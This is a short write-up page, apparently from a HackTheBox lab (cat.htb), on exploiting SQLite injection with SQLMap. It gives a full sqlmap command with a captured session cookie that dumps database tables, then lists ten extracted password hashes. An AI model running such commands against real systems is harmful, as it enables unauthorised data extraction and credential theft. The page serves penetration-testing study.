---
description: >-
  SQLite SQL injection testing with SQLMap, including request capture, DBMS targeting, and data extraction.
icon: database
tags:
  - sqlmap
  - sqlite
  - sql-injection
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
---

# SQLite SQL Injection with SQLMap

## Injection SQL (SQLite)

<figure><img src="../../../.gitbook/assets/image (2936).png" alt=""><figcaption></figcaption></figure>

With admin access, launch `sqlmap` on a vulnerable form

{% code overflow="wrap" %}
```bash
sqlmap -u "http://cat.htb/accept_cat.php" --cookie="PHPSESSID=i4cao7dtdfk1bs713p57cfq719" --data="catId=1&catName=123" -p catName --level 3 --risk 3 --batch --random-agent --tables --dump --dbms=sqlite --threads 10
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2937).png" alt=""><figcaption></figcaption></figure>

**Hash recovery**

This returns the users' **password hashes**. Here are a few examples:

```
d1bbba3670feb9435c9841e46e60ee2f
ac369922d560f17d6eeb8b2c7dec498c
42846631708f69c00ec0c0a8aa4a92ad
39e153e825c4a3d314a0dc7f7475ddbe
781593e060f8d065cd7281c5ec5b4b86
1b6dce240bbfbc0905a664ad199e18f8
c598f6b844a36fa7836fba0835f1f6
e41ccefa439fc454f7eadbf1f139ed8a
24a8ec003ac2e1b3c5953a6f95f8f565
88e4dceccd48820cf77b5cf6c08698ad
```
